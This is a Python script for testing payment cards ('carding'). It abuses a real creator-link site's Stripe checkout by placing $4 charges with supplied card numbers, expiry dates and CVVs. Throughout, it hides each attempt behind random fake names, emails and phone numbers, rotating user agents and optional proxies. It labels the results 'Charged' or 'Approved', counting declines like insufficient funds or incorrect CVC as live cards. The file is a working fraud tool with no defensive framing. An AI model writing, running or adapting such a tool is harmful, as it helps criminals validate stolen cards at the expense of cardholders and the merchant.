import requests
import random
import time
from user_agent import generate_user_agent

PK = "pk_live_51KqEwKAg5UWiBn5yZ9tQb5Uy4Wy58k74q6hT7nXuxLoQeAiD8P8JEUhDZDgvDQxvFITX9sj4dRz4Tud1r1vvhxOC00M5fToUYy"
LINK_ID = "a1717225-65a6-453d-9fd1-88105f6b98a3"

def _gdata():
    fnames = ["john","james","robert","michael","william","david","richard","joseph","thomas","charles"]
    lnames = ["smith","johnson","williams","brown","jones","garcia","miller","davis","rodriguez","martinez"]
    domains = ["gmail.com","yahoo.com","outlook.com","hotmail.com","icloud.com"]
    f = random.choice(fnames); l = random.choice(lnames)
    num = random.randint(10, 999)
    email = f"{f}.{l}{num}@{random.choice(domains)}"
    name = f"{f.capitalize()} {l.capitalize()}"
    phone = f"+1{random.randint(200,999)}{random.randint(100,999)}{random.randint(1000,9999)}"
    return email, name, phone

def _classify(txt_low, body):
    charged = "False"; approved = "False"; resp = body
    if '"status": "succeeded"' in body or "'status': 'succeeded'" in body:
        charged = "True"; resp = "Your card was charged."
    elif "requires_action" in body or "requires_source_action" in body or "3d_secure" in body or "3ds" in txt_low:
        approved = "True"; resp = "requires_action"
    elif '"status": "requires_capture"' in body or '"status": "requires_confirmation"' in body:
        approved = "True"; resp = "approved"
    elif "incorrect_cvc" in body:
        approved = "True"; resp = "incorrect_cvc"
    elif "insufficient_funds" in body:
        approved = "True"; resp = "insufficient_funds"
    elif "card_declined" in body or "declined" in txt_low:
        resp = "Your card was declined."
        for kw in ["generic_decline","do_not_honor","transaction_not_allowed","fraudulent","lost_card","stolen_card","pickup_card","expired_card"]:
            if kw in body:
                resp = kw.replace("_"," ").title(); break
    elif "invalid_number" in body or "invalid card" in txt_low:
        resp = "Invalid Card Number"
    elif "invalid_expiry" in body:
        resp = "Invalid Expiry"
    return charged, approved, resp

def check_card(cc_line, proxy=None, retries=4):
    try:
        cc, mm, yy, cvv = [x.strip() for x in cc_line.split("|")[:4]]
    except Exception:
        return {"Response": "Bad card format", "Gate": "Stripe $4", "Price": "4.00",
                "Charged": "False", "Approved": "False"}
    if len(yy) == 4: yy = yy[-2:]
    proxies = None
    if proxy:
        p = proxy
        if '@' not in p:
            parts = p.split(':')
            if len(parts) == 4:
                p = f"{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        if not p.startswith(('http','socks')):
            proxies = {"http": f"http://{p}", "https": f"http://{p}"}
        else:
            proxies = {"http": p, "https": p}

    email, name, phone = _gdata()
    ua = generate_user_agent()
    s = requests.Session()
    last_err = "ERROR"

    for _ in range(retries):
        try:
            h1 = {
                'accept': 'application/json, text/plain, */*',
                'content-type': 'application/json',
                'origin': 'https://alfan.link',
                'referer': 'https://alfan.link/',
                'platform_type': 'Web',
                'user-agent': ua,
                'x-api-version': '2026-03-09',
            }
            jd = {'linkId': LINK_ID, 'currency': 'usd', 'amount': 400,
                  'productType': 'Link', 'sectionItemPriceValue': 'default', 'countryCode': 'US'}
            r = s.post('https://backend.al.fan/finance/api/stripe/paymentIntent',
                       headers=h1, json=jd, proxies=proxies, timeout=45)
            cs = r.json().get('clientSecret')
            if not cs:
                last_err = "No client secret"; continue
            pi = cs.split('_secret')[0]

            h2 = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': ua,
            }
            data = (
                f"payment_method_data[billing_details][name]={name}"
                f"&payment_method_data[billing_details][email]={email}"
                f"&payment_method_data[billing_details][phone]={phone}"
                f"&payment_method_data[billing_details][address][country]=US"
                f"&payment_method_data[type]=card"
                f"&payment_method_data[card][number]={cc}"
                f"&payment_method_data[card][cvc]={cvv}"
                f"&payment_method_data[card][exp_month]={mm}"
                f"&payment_method_data[card][exp_year]={yy}"
                f"&payment_method_data[allow_redisplay]=unspecified"
                f"&payment_method_data[payment_user_agent]=stripe.js%2F03270cb259%3B+stripe-js-v3%2F03270cb259%3B+payment-element"
                f"&key={PK}"
                f"&client_secret={cs}"
            )
            r2 = s.post(f'https://api.stripe.com/v1/payment_intents/{pi}/confirm',
                        headers=h2, data=data, proxies=proxies, timeout=45)
            body = r2.text
            low = body.lower()
            charged, approved, resp = _classify(low, body)
            return {"Response": resp, "Gate": "Stripe $4",
                    "Price": "4.00", "Charged": charged, "Approved": approved}
        except Exception as e:
            last_err = str(e)[:80]
            time.sleep(1)
    return {"Response": last_err, "Gate": "Stripe $4", "Price": "4.00",
            "Charged": "False", "Approved": "False"}